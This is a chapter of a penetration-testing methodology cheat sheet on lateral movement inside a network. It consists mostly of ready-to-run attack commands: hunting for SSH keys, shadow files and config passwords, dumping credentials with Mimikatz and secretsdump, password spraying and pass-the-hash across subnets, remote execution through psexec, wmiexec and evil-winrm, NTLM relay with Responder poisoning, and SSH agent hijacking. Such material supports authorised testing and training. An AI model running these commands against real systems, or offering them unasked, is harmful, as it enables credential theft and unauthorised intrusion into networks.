# 03 · Lateral Movement

> Phase goal: Move from one compromised host to another within the same network.
> Reuse credentials, abuse trust relationships, relay attacks.

---

## Methodology

```
1. Enumerate local users, groups, sessions on current host
2. Check for credential material — files, memory, registry
3. Identify reachable hosts from current position
4. Test discovered credentials against all reachable services
5. Repeat full enumeration on each new host
```

---

## Local Enumeration Before Moving

```bash
# Linux
cat /etc/passwd
cat /etc/shadow  # if readable
ls /home/
ss -tulpn         # listening services
ps aux            # running processes

# Windows
net users
net localgroup administrators
query user         # logged-in users
cmdkey /list       # stored credentials
```

---

## Credential Material Hunting

### Linux

```bash
# SSH keys
find / -name "id_rsa" -o -name "id_ecdsa" -o -name "id_ed25519" 2>/dev/null
find / -name "*.pem" -o -name "*.key" 2>/dev/null
cat ~/.ssh/config   # may reveal other hosts

# Bash history
cat ~/.bash_history
cat /root/.bash_history

# App configs
find / -name ".env" -o -name "config.php" -o -name "database.yml" 2>/dev/null | \
  xargs grep -l "password" 2>/dev/null

# Database dumps
find / -name "*.sql" -o -name "*.db" -o -name "*.sqlite" 2>/dev/null
```

### Windows — in-memory credentials

```powershell
# Mimikatz — dump plaintext creds (requires SYSTEM)
.\mimikatz.exe "privilege::debug" "sekurlsa::logonpasswords" exit

# Mimikatz — dump hashes from SAM
.\mimikatz.exe "privilege::debug" "lsadump::sam" exit

# From Linux — if SYSTEM access
impacket-secretsdump <domain>/<user>:<pass>@$TARGET
impacket-secretsdump -sam SAM -security SECURITY -system SYSTEM LOCAL
```

---

## Pass-the-Hash

```bash
# NetExec (nxc) — test NTLM hash (crackmapexec's unmaintained; nxc is its successor)
nxc smb $TARGET -u <user> -H <NTLM_hash>
nxc smb 10.10.10.0/24 -u <user> -H <NTLM_hash> --continue-on-success

# Evil-WinRM
evil-winrm -i $TARGET -u <user> -H <NTLM_hash>

# impacket
impacket-psexec <domain>/<user>@$TARGET -hashes :<NTLM_hash>
impacket-wmiexec <domain>/<user>@$TARGET -hashes :<NTLM_hash>
impacket-smbexec <domain>/<user>@$TARGET -hashes :<NTLM_hash>
```

---

## Pass-the-Password

```bash
# Spray across subnet
nxc smb 10.10.10.0/24 -u <user> -p <pass> --continue-on-success

# Test against specific services
evil-winrm -i $TARGET -u <user> -p <pass>
ssh <user>@$TARGET
impacket-psexec <domain>/<user>:<pass>@$TARGET
```

---

## Remote Execution Methods

### WinRM / Evil-WinRM

```bash
evil-winrm -i $TARGET -u <user> -p <pass>
evil-winrm -i $TARGET -u <user> -H <NTLM_hash>

# Upload file
upload /path/to/local/file.exe C:\Windows\Temp\file.exe

# Download file
download C:\Windows\Temp\file.txt /local/path/
```

### PsExec (noisy — creates service)

```bash
impacket-psexec <domain>/<user>:<pass>@$TARGET
impacket-psexec <domain>/<user>@$TARGET -hashes :<NTLM_hash>
```

### WMI (quieter than PsExec)

```bash
impacket-wmiexec <domain>/<user>:<pass>@$TARGET
impacket-wmiexec <domain>/<user>@$TARGET -hashes :<NTLM_hash>

# From Windows
wmic /node:$TARGET /user:<user> /password:<pass> process call create "cmd /c whoami > C:\output.txt"
```

### SMBExec

```bash
impacket-smbexec <domain>/<user>:<pass>@$TARGET
```

### NetExec execution

```bash
# Run command
nxc smb $TARGET -u <user> -p <pass> -x "whoami"
nxc winrm $TARGET -u <user> -p <pass> -x "whoami"

# Run PowerShell
nxc smb $TARGET -u <user> -p <pass> -X "Get-Process"
```

---

## NTLM Relay

```bash
# Requires: SMB signing disabled on target
# Check signing
nxc smb 10.10.10.0/24 --gen-relay-list targets_no_signing.txt

# Set up relay
impacket-ntlmrelayx -tf targets_no_signing.txt -smb2support

# Trigger authentication (responder, LLMNR/NBT-NS poisoning)
sudo responder -I tun0 -rdw
```

Where the targets have SMB signing enforced, coerce authentication toward a relay target instead of waiting for it (PetitPotam/PrinterBug/Coercer) — see [06 · Active Directory](06-active-directory.md#ntlm-relay-via-coercion).

---

## SSH Agent Forwarding Abuse

```bash
# If SSH_AUTH_SOCK visible in env
env | grep SSH_AUTH_SOCK
ssh-add -l

# Hijack agent socket
SSH_AUTH_SOCK=/tmp/ssh-xxx/agent.xxx ssh-add -l
SSH_AUTH_SOCK=/tmp/ssh-xxx/agent.xxx ssh <user>@<next_host>
```

---

## Checklist — Lateral Movement Complete?

- [ ] All credential material on current host found
- [ ] NTLM hashes / plaintext creds extracted if possible
- [ ] All discovered creds tested against all reachable hosts
- [ ] New hosts added to scope and fully enumerated
- [ ] Network diagram updated
- [ ] Each lateral movement path documented in SysReptor

---

*[← Back to Index](./README.md)*
